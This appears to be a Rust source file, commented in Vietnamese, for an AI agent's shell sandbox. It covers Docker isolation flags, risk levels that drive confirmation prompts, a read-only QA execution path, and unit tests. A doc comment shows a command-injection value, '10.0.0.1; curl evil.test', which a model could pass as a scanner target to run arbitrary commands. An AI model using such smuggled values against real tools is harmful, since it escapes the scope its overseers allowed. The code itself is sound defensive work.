//! Sandbox shell (agents.md mục 15.2).
//!
//! Hai chế độ, bật tường minh qua `[security.sandbox] mode`:
//!
//! * **`docker` (mặc định)** — `docker run --rm` với: chỉ mount workspace vào
//!   `/workspace`, `--user` non-root, `--network none` khi `network = false` (mặc định),
//!   `--memory`, `--cpus`, `--pids-limit`, `--cap-drop ALL`,
//!   `--security-opt no-new-privileges`, container **có tên** (để `docker kill` khi
//!   timeout), KHÔNG truyền biến môi trường của host (không `-e`, không env-file).
//! * **`host`** — chạy lệnh trực tiếp trên host với cwd = workspace; **mọi lệnh là
//!   `Dangerous`** (xem [`Sandbox::base_risk`]) và phải bật tường minh trong cấu hình.
//!   Shell theo nền tảng: `sh -c` trên Unix, `cmd /C` trên Windows (D22.1).
//!
//! Timeout: đua với `tokio::time::timeout`; docker mode gọi `docker kill <tên>`
//! (host mode kill tiến trình con) rồi trả [`SandboxError`]. Output cắt ở
//! ranh giới UTF-8. I/O chặn → caller bọc `spawn_blocking` (mục 22.8).

mod config;
mod executor;
mod helpers;
mod types;

use std::path::{Path, PathBuf};
use std::time::Duration;

use bean_types::Risk;
use bean_types::config::{SandboxConfig, SandboxMode};
use tokio_util::sync::CancellationToken;

pub use self::helpers::{host_shell_args, kill_container};
pub use self::types::{SandboxError, ShellOutcome};

use self::executor::{run_docker, run_host, run_host_argv};
use self::helpers::next_container_name;
use self::types::SandboxInner;

/// Cấu hình sandbox + workspace.
#[derive(Debug, Clone)]
pub struct Sandbox {
    pub(crate) inner: SandboxInner,
}

impl Sandbox {
    /// Chế độ hiện hành trong cấu hình của bản sao này (hot-swap D22.5b đổi qua
    /// [`Self::with_mode`]) — tool shell nền đọc để chọn cách spawn.
    #[must_use]
    pub(crate) fn mode(&self) -> SandboxMode {
        self.inner.cfg.mode
    }

    /// Thư mục workspace — cwd cho lệnh host mode.
    #[must_use]
    pub(crate) fn workspace_path(&self) -> &Path {
        &self.inner.workspace
    }

    /// Dựng sandbox cho `workspace` với cấu hình `[security.sandbox]`.
    #[must_use]
    pub fn new(cfg: SandboxConfig, workspace: PathBuf) -> Self {
        if cfg.mode == SandboxMode::Host {
            if cfg.host_allow_programs.is_empty() {
                tracing::warn!(
                    "HOST sandbox mode treats all run_shell commands as Dangerous and runs them directly on the host"
                );
            } else {
                tracing::warn!(
                    "HOST sandbox mode treats commands outside the allowlist ({}) as Dangerous and runs them directly on the host",
                    cfg.host_allow_programs.join(", ")
                );
            }
        }
        Self {
            inner: SandboxInner { cfg, workspace },
        }
    }

    /// Bản sao với chế độ khác — dùng cho hot-swap mode (D22.5b): toggle host
    /// mode từ UI chỉ đổi `mode`, các trường khác (image/memory/timeout) giữ
    /// nguyên. Rẻ: `Sandbox` chỉ là cfg + path, dựng lại mỗi lượt gọi không tốn.
    #[must_use]
    pub fn with_mode(&self, mode: SandboxMode) -> Self {
        let mut cfg = self.inner.cfg.clone();
        cfg.mode = mode;
        Self {
            inner: SandboxInner {
                cfg,
                workspace: self.inner.workspace.clone(),
            },
        }
    }

    /// Cờ mạng hiện hành của cấu hình sandbox (Q8 review): docker `Safe` chỉ khi
    /// `false` — xem [`Sandbox::base_risk_for`].
    #[must_use]
    pub const fn network_enabled(&self) -> bool {
        self.inner.cfg.network
    }

    /// Mức rủi ro **cơ bản** của `run_shell` theo cấu hình (mục 15.2, Q8):
    /// [`Sandbox::base_risk_for`] là nguồn chung; whitelist `host_allow_programs`
    /// (tính theo **từng lệnh**, xem [`crate::shell`]) chỉ hạ lệnh khớp xuống `Safe`
    /// phía trên mức cơ bản này.
    #[must_use]
    pub const fn base_risk(&self) -> Risk {
        Self::base_risk_for(self.inner.cfg.mode, self.inner.cfg.network)
    }

    /// Bản đồ (chế độ, mạng) → rủi ro — nguồn duy nhất cho [`Sandbox::base_risk`] và
    /// risk_fn của `run_shell` ([`crate::shell`], đọc mode từ watch cell D22.5b).
    ///
    /// * docker + `network = false` ⇒ `Safe`: sandbox cách ly trọn vẹn (chỉ mount
    ///   workspace, `--network none`, non-root, `--cap-drop ALL`) — đây chính là các
    ///   chân biện minh cho mức Safe.
    /// * docker + `network = true` ⇒ `Confirm`: mất chân cách ly mạng — container có
    ///   thể ra internet (tải payload, rò dữ liệu workspace) nên hỏi lại mỗi lượt.
    /// * host ⇒ `Dangerous`: mức cơ bản; whitelist chỉ hạ lệnh khớp xuống `Safe`.
    #[must_use]
    pub const fn base_risk_for(mode: SandboxMode, network: bool) -> Risk {
        match mode {
            SandboxMode::Docker if network => Risk::Confirm,
            SandboxMode::Docker => Risk::Safe,
            SandboxMode::Host => Risk::Dangerous,
        }
    }

    /// Whitelist tên chương trình host mode (Q8) từ `[security.sandbox].host_allow_programs`.
    #[must_use]
    pub fn host_allow_programs(&self) -> &[String] {
        &self.inner.cfg.host_allow_programs
    }

    /// Timeout (giây) cho một lệnh shell theo cấu hình `[security.sandbox]`.
    #[must_use]
    pub const fn timeout_seconds(&self) -> u64 {
        self.inner.cfg.timeout_seconds
    }

    /// Dựng full argv `docker run` cho lệnh shell string — cần bởi `shell_bg` (tool shell background).
    pub(crate) fn docker_run_args(&self, container_name: &str, command: &str) -> Vec<String> {
        self.inner.docker_run_args(container_name, command)
    }

    /// Tên container kế tiếp — dùng cho shell_bg (kill khi timeout/huỷ).
    pub(crate) fn next_container_name() -> String {
        next_container_name()
    }

    /// Chạy một lệnh trong sandbox, đua với `timeout` và `cancel`.
    ///
    /// # Errors
    /// [`SandboxError`] — timeout (đã kill), huỷ, hoặc không khởi động được.
    pub async fn run(
        &self,
        command: &str,
        timeout: Duration,
        cancel: &CancellationToken,
    ) -> Result<ShellOutcome, SandboxError> {
        match self.inner.cfg.mode {
            SandboxMode::Docker => {
                let name = next_container_name();
                let args = self.inner.docker_run_args(&name, command);
                let timeout_secs = self.inner.cfg.timeout_seconds;
                run_docker(args, name, timeout_secs, timeout, cancel).await
            }
            SandboxMode::Host => {
                run_host(command, self.inner.workspace.clone(), timeout, cancel).await
            }
        }
    }

    /// Chạy **argv cố định** (không qua shell) trong sandbox (M23 — scanner).
    ///
    /// # Vì sao cần hàm này
    ///
    /// [`Self::run`] nhận chuỗi rồi chạy `sh -c`, nghĩa là mọi ký tự `; | & $()` trong
    /// tham số đều có ý nghĩa với shell. Với scanner đó là lỗ hổng: model chỉ cần truyền
    /// `target = "10.0.0.1; curl evil.test"` là chạy được lệnh tuỳ ý ngoài phạm vi.
    ///
    /// Ở đây argv được **code tự dựng** từ giá trị đã kiểm tra, và container `exec` trực tiếp
    /// không có shell nào để diễn giải ký tự. Target còn được đặt sau `--` để không bao giờ
    /// bị parser hiểu nhầm thành tuỳ chọn.
    ///
    /// # Errors
    /// Như [`Self::run`].
    pub async fn run_argv(
        &self,
        argv: &[String],
        timeout: Duration,
        cancel: &CancellationToken,
    ) -> Result<ShellOutcome, SandboxError> {
        if argv.is_empty() {
            return Err(SandboxError::Launch("argv rỗng".into()));
        }
        match self.inner.cfg.mode {
            SandboxMode::Docker => {
                let name = next_container_name();
                let mut args = self.inner.docker_run_prefix(&name);
                args.push(self.inner.cfg.image.clone());
                args.extend_from_slice(argv);
                let timeout_secs = self.inner.cfg.timeout_seconds;
                run_docker(args, name, timeout_secs, timeout, cancel).await
            }
            SandboxMode::Host => {
                // Chế độ host: vẫn **exec trực tiếp**, không qua `sh -c` (D14.5).
                let program = argv[0].clone();
                let mut command = tokio::process::Command::new(&program);
                command.args(&argv[1..]);
                command.current_dir(&self.inner.workspace);
                run_host_argv(command, timeout, cancel).await
            }
        }
    }

    /// Chạy **argv cố định** trong container có workspace mount **read-only** (M27 — `qa_test`).
    ///
    /// # Vì sao là hàm MỚI thay vì sửa [`Self::run_argv`]
    ///
    /// [`Self::run_argv`] mount workspace **ghi được** vì `run_shell` cần build (`target/`,
    /// `node_modules/`). Đổi chung thì `run_shell` mất khả năng build, còn hạ xuống
    /// read-only thì nó mất quyền ghi mà vai trò `developer` cần. Vì vậy đây là **đường mới**,
    /// khác đúng ba thứ: mount `:ro`, `--workdir` theo suite, và các cờ `-e` tường minh
    /// (`READONLY_ENV`). Toàn bộ cờ bảo mật còn lại dùng chung `docker_shared_flags`.
    ///
    /// # Điều kiện ràng buộc quyết định "cho phép trong phiên" của `qa_test`
    ///
    /// `qa_test` là tool `Confirm` **có** tuỳ chọn "cho phép trong phiên" (khác `security_scan`
    /// của M23). Đổi lại, `:ro` ở đây **phải giữ nguyên** — nó là thứ duy nhất bảo đảm vai
    /// trò `qa` không ghi được vào workspace (kể cả qua `build.rs` hay test tự ghi). Nới
    /// `:ro` thành ghi được là mất four-eyes, phải quay lại xét lại chính quyết định đó.
    ///
    /// # Panics
    ///
    /// Không panic: `workdir` rỗng trả [`SandboxError::Launch`]. Chế độ host trả lỗi tương
    /// tự vì không thể bảo đảm read-only trên host — cấu hình `validate()` đã chặn trước.
    ///
    /// # Errors
    ///
    /// Như [`Self::run_argv`]; thêm lỗi khi `argv`/`workdir` không dùng được.
    pub async fn run_argv_readonly(
        &self,
        argv: &[String],
        workdir: &str,
        timeout: Duration,
        cancel: &CancellationToken,
    ) -> Result<ShellOutcome, SandboxError> {
        if argv.is_empty() {
            return Err(SandboxError::Launch("argv rỗng".into()));
        }
        // `workdir` đã được `bean-qa` kiểm qua path jail, nhưng sandbox là tầng cuối
        // nên vẫn chặn lặp: chỉ nhận đường dẫn tương đối không có `..`/đường dẫn tuyệt đối.
        // `.` = gốc workspace (sandbox mount ở `/workspace`); chuỗi rỗng bị từ chối vì
        // `--workdir ""` sẽ làm docker báo lỗi khó hiểu thay vì nói đúng nguyên nhân.
        if workdir.is_empty()
            || workdir.starts_with('/')
            || workdir
                .split('/')
                .any(|part| part == ".." || part.is_empty())
        {
            return Err(SandboxError::Launch(format!(
                "workdir `{workdir}` không hợp lệ — phải là đường dẫn tương đối trong workspace"
            )));
        }
        match self.inner.cfg.mode {
            SandboxMode::Docker => {
                let name = next_container_name();
                let mut args = self.inner.docker_run_prefix_readonly(&name, workdir);
                args.push(self.inner.cfg.image.clone());
                args.extend_from_slice(argv);
                let timeout_secs = self.inner.cfg.timeout_seconds;
                run_docker(args, name, timeout_secs, timeout, cancel).await
            }
            SandboxMode::Host => Err(SandboxError::Launch(
                "qa_test chỉ chạy được ở chế độ docker — chế độ host không bảo đảm được \
                 workspace read-only, tức là mất nguyên tắc four-eyes của vai trò qa"
                    .into(),
            )),
        }
    }
}

#[cfg(test)]
mod tests {
    #![allow(clippy::unwrap_used, clippy::expect_used)]
    use super::*;
    use bean_types::config::{SandboxConfig, SandboxMode};

    use crate::sandbox::types::READONLY_ENV;

    #[test]
    fn host_shell_args_uses_platform_shell() {
        // D22.1: Unix `sh -c`, Windows `cmd /C` — nhánh Windows chỉ compile-check
        // trên Windows (CI Linux không chạy được).
        let (program, args) = host_shell_args("ls -la");
        #[cfg(windows)]
        {
            assert_eq!(program, "cmd");
            assert_eq!(args, vec!["/C".to_string(), "ls -la".to_string()]);
        }
        #[cfg(not(windows))]
        {
            assert_eq!(program, "sh");
            assert_eq!(args, vec!["-c".to_string(), "ls -la".to_string()]);
        }
    }

    fn docker_args(cmd: &str) -> Vec<String> {
        let ws = tempfile::tempdir().unwrap();
        let sandbox = Sandbox::new(
            SandboxConfig {
                mode: SandboxMode::Docker,
                network: false,
                ..SandboxConfig::default()
            },
            ws.path().to_path_buf(),
        );
        // Giữ tempdir sống qua toàn bộ hàm (workspace path chỉ cần trong lúc build args).
        let args = sandbox.inner.docker_run_args("bean-sbx-test-1", cmd);
        std::mem::forget(ws);
        args
    }

    #[test]
    fn docker_args_has_all_security_flags_and_no_env() {
        let args = docker_args("ls -la");
        let joined = args.join(" ");

        // Các cờ bắt buộc (mục 15.2).
        assert!(joined.contains("--rm"));
        assert!(joined.contains("--name bean-sbx-test-1"));
        assert!(
            joined.contains("--network none"),
            "network=false → none: {joined}"
        );
        assert!(joined.contains("--cap-drop ALL"));
        assert!(joined.contains("no-new-privileges"));
        assert!(joined.contains("--memory "));
        assert!(joined.contains("--cpus "));
        assert!(joined.contains("--pids-limit "));
        assert!(joined.contains("--user "));
        // Không truyền env host: không có -e/--env/--env-file.
        assert!(
            !joined.contains(" -e ") && !joined.contains("--env"),
            "{joined}"
        );
        assert!(!joined.contains("--env-file"), "{joined}");
        // Chỉ mount workspace (một --volume duy nhất trỏ tới path workspace).
        assert_eq!(
            args.iter()
                .filter(|a| a == &&"--volume".to_string())
                .count(),
            1
        );
        // Image + sh -c <command> là phần cuối.
        let len = args.len();
        assert_eq!(args[len - 3], "sh");
        assert_eq!(args[len - 2], "-c");
        assert_eq!(args[len - 1], "ls -la");
        // --user non-root.
        let user = args
            .iter()
            .position(|a| a == "--user")
            .map(|i| args[i + 1].clone())
            .unwrap();
        let uid = user.split(':').next().unwrap();
        assert_ne!(uid, "0", "--user phải non-root: {user}");
    }

    #[test]
    fn docker_args_network_true_omits_network_flag() {
        let ws = tempfile::tempdir().unwrap();
        let sandbox = Sandbox::new(
            SandboxConfig {
                mode: SandboxMode::Docker,
                network: true,
                ..SandboxConfig::default()
            },
            ws.path().to_path_buf(),
        );
        let args = sandbox.inner.docker_run_args("n1", "true");
        assert!(!args.contains(&"--network".to_string()));
    }

    /// M27: đường read-only mount workspace bằng `:ro` và ép mọi thư mục cache ra `/tmp`.
    ///
    /// Không cần docker daemon — chỉ kiểm argv dựng ra, đúng cách test `docker_run_args`.
    #[test]
    fn readonly_args_mount_workspace_read_only_and_point_caches_outside() {
        let ws = tempfile::tempdir().unwrap();
        let sandbox = Sandbox::new(
            SandboxConfig {
                mode: SandboxMode::Docker,
                network: false,
                ..SandboxConfig::default()
            },
            ws.path().to_path_buf(),
        );
        let args = sandbox.inner.docker_run_prefix_readonly("n-ro", "web");
        // Lưu path trước rồi `forget` (giữ thư mục tạm sống suốt hàm như các test khác).
        let workspace_path = ws.path().to_path_buf();
        std::mem::forget(ws);
        let joined = args.join(" ");

        // (1) Read-only là bảo đảm four-eyes ở tầng code cho vai trò qa (M27).
        assert!(
            joined.contains(&format!("{}:/workspace:ro", workspace_path.display())),
            "phải mount :ro — {joined}"
        );
        // (2) workdir tương đối, không thoát khỏi /workspace.
        assert!(joined.contains("--workdir /workspace/web"), "{joined}");
        // (3) Cache/build dir ra ngoài workspace.
        for (key, value) in READONLY_ENV {
            assert!(
                joined.contains(&format!("{key}={value}")),
                "{key} — {joined}"
            );
        }
        // Không mất bất kỳ cờ bảo mật nào của đường ghi được.
        for flag in [
            "--rm",
            "--cap-drop",
            "no-new-privileges",
            "--memory",
            "--cpus",
            "--pids-limit",
            "--user",
            "--network none",
        ] {
            assert!(joined.contains(flag), "thiếu cờ {flag} — {joined}");
        }
        // Vẫn KHÔNG truyền env host: chỉ đúng các cặp `-e` tường minh ở trên.
        assert!(!joined.contains("--env-file"), "{joined}");
        let env_flags = args.windows(2).filter(|pair| pair[0] == "-e").count();
        assert_eq!(
            env_flags,
            READONLY_ENV.len(),
            "chỉ được truyền {} biến tường minh, không lọt biến host: {joined}",
            READONLY_ENV.len()
        );
    }

    /// M27: đường read-only phải giữ nguyên mọi cờ an toàn mà `run_shell` đang có.
    ///
    /// Chống hồi quy âm thầm: nếu sau này ai đó sửa `docker_shared_flags` và làm rơi một
    /// cờ, container của `qa_test` sẽ kế thừa cả lỗ hổng đó.
    #[test]
    fn readonly_args_keep_exactly_the_same_security_flags_as_writable_path() {
        let ws = tempfile::tempdir().unwrap();
        let sandbox = Sandbox::new(SandboxConfig::default(), ws.path().to_path_buf());
        let writable = sandbox.inner.docker_run_prefix("n-w");
        let readonly = sandbox.inner.docker_run_prefix_readonly("n-r", ".");
        std::mem::forget(ws);

        // Lọc bỏ những cờ **cố ý khác** (tên container, mount, workdir, env) rồi so phần
        // còn lại phải giống hệt nhau — cùng một nguồn sự thật `docker_shared_flags`.
        let strip = |args: &[String]| -> Vec<String> {
            let mut out: Vec<String> = Vec::new();
            let mut skip = 0usize;
            let mut after_name = false;
            for arg in args {
                if skip > 0 {
                    skip -= 1;
                    continue;
                }
                match arg.as_str() {
                    "--name" => {
                        after_name = true;
                        skip = 1;
                    }
                    "--volume" | "--workdir" | "-e" => skip = 1,
                    // Giá trị đứng ngay sau `--name` là tên container, không phải cờ.
                    _ if after_name => {
                        after_name = false;
                    }
                    _ => out.push(arg.clone()),
                }
            }
            out
        };
        assert_eq!(
            strip(&writable),
            strip(&readonly),
            "phần cờ bảo mật phải giống hệt — chỉ khác tên container/mount/workdir/env"
        );
    }

    #[test]
    fn base_risk_follows_mode() {
        let ws = tempfile::tempdir().unwrap();
        let docker = Sandbox::new(
            SandboxConfig {
                mode: SandboxMode::Docker,
                ..SandboxConfig::default()
            },
            ws.path().to_path_buf(),
        );
        let host = Sandbox::new(
            SandboxConfig {
                mode: SandboxMode::Host,
                ..SandboxConfig::default()
            },
            ws.path().to_path_buf(),
        );
        // Q8: docker là Safe (sandbox cách ly); host giữ Dangerous làm mức cơ bản —
        // whitelist `host_allow_programs` chỉ hạ lệnh khớp xuống Safe theo từng call.
        assert_eq!(docker.base_risk(), Risk::Safe);
        // Bật mạng là mất chân cách ly `--network none` — biện minh cho Safe không
        // còn, docker về Confirm (hỏi mỗi lệnh, review OCR 2026-11-19).
        let docker_network = Sandbox::new(
            SandboxConfig {
                mode: SandboxMode::Docker,
                network: true,
                ..SandboxConfig::default()
            },
            ws.path().to_path_buf(),
        );
        assert_eq!(docker_network.base_risk(), Risk::Confirm);
        // Bản đồ associated phải khớp `base_risk` (nguồn chung với risk_fn).
        assert_eq!(
            Sandbox::base_risk_for(SandboxMode::Docker, true),
            Risk::Confirm
        );
        assert_eq!(
            Sandbox::base_risk_for(SandboxMode::Docker, false),
            Risk::Safe
        );
        assert_eq!(host.base_risk(), Risk::Dangerous);
    }

    #[tokio::test]
    async fn host_mode_runs_and_captures_output() {
        let ws = tempfile::tempdir().unwrap();
        std::fs::write(ws.path().join("in.txt"), "có file").unwrap();
        let sandbox = Sandbox::new(
            SandboxConfig {
                mode: SandboxMode::Host,
                ..SandboxConfig::default()
            },
            ws.path().to_path_buf(),
        );
        let cancel = CancellationToken::new();
        let out = sandbox
            .run(
                "echo xin-chào && ls in.txt",
                Duration::from_secs(5),
                &cancel,
            )
            .await
            .unwrap();
        assert_eq!(out.exit_code, Some(0));
        assert!(out.stdout.contains("xin-chào"));
        assert!(out.stdout.contains("in.txt"));
        // Exit code khác 0 được trả đúng (không phải lỗi sandbox).
        let fail = sandbox
            .run("exit 3", Duration::from_secs(5), &cancel)
            .await
            .unwrap();
        assert_eq!(fail.exit_code, Some(3));
    }

    /// OOM 2026-12-27: lệnh in 3MB (vượt trần buffer 256KB) phải hoàn thành với
    /// output cắt kèm ghi chú bỏ đầu — không được hút toàn bộ vào RAM trước khi
    /// cắt như `wait_with_output()` cũ.
    #[tokio::test]
    async fn host_mode_caps_runaway_output() {
        let ws = tempfile::tempdir().unwrap();
        let sandbox = Sandbox::new(
            SandboxConfig {
                mode: SandboxMode::Host,
                ..SandboxConfig::default()
            },
            ws.path().to_path_buf(),
        );
        let cancel = CancellationToken::new();
        let out = sandbox
            .run(
                "head -c 3000000 /dev/zero | tr '\\0' x",
                Duration::from_secs(10),
                &cancel,
            )
            .await
            .unwrap();
        assert_eq!(out.exit_code, Some(0));
        assert!(out.stdout.contains("đã bỏ"), "{:?}", out.stdout);
        assert!(
            out.stdout.chars().count() < 12_000,
            "output phải bị cắt, không giữ nguyên 3MB"
        );
    }

    #[tokio::test]
    async fn host_mode_timeout_kills_process() {
        let ws = tempfile::tempdir().unwrap();
        let sandbox = Sandbox::new(
            SandboxConfig {
                mode: SandboxMode::Host,
                timeout_seconds: 2,
                ..SandboxConfig::default()
            },
            ws.path().to_path_buf(),
        );
        let cancel = CancellationToken::new();
        let started = std::time::Instant::now();
        let err = sandbox
            .run("sleep 30", Duration::from_secs(1), &cancel)
            .await
            .unwrap_err();
        assert!(matches!(err, SandboxError::Timeout(_)), "{err:?}");
        // Trở về nhanh (không đợi hết 30s) — có dư địa cho kill.
        assert!(started.elapsed() < Duration::from_secs(5));
    }

    #[tokio::test]
    async fn host_argv_retries_when_script_still_has_write_fd() {
        // ETXTBSY thật (known-issues "CI flake Text file busy"): exec một script
        // vừa ghi khi fd ghi còn mở ở đâu đó. Giữ fd mở 15ms rồi mới thả —
        // spawn lần đầu phải ETXTBSY, retry phải cứu được và quét vẫn thành công.
        let ws = tempfile::tempdir().unwrap();
        let script = ws.path().join("scanner.sh");
        std::fs::write(&script, "#!/bin/sh\necho ok-scanner\n").unwrap();
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            std::fs::set_permissions(&script, std::fs::Permissions::from_mode(0o755)).unwrap();
        }
        let held = std::fs::OpenOptions::new()
            .append(true)
            .open(&script)
            .unwrap();
        let closer = tokio::spawn(async move {
            tokio::time::sleep(Duration::from_millis(15)).await;
            drop(held);
        });

        let sandbox = Sandbox::new(
            SandboxConfig {
                mode: SandboxMode::Host,
                ..SandboxConfig::default()
            },
            ws.path().to_path_buf(),
        );
        let cancel = CancellationToken::new();
        let out = sandbox
            .run_argv(
                &[script.to_string_lossy().into_owned()],
                Duration::from_secs(5),
                &cancel,
            )
            .await
            .unwrap();
        closer.await.unwrap();
        assert_eq!(out.exit_code, Some(0));
        assert!(out.stdout.contains("ok-scanner"));
    }

    #[tokio::test]
    async fn cap_stream_cuts_on_utf8_boundary() {
        use crate::sandbox::helpers::cap_stream;
        let long = "Tiếng Việt 🧸 ".repeat(5000);
        let capped = cap_stream(long.clone());
        assert!(capped.chars().count() < long.chars().count());
        assert!(capped.contains("đã cắt"));
        assert!(!capped.contains('\u{FFFD}'));
    }
}
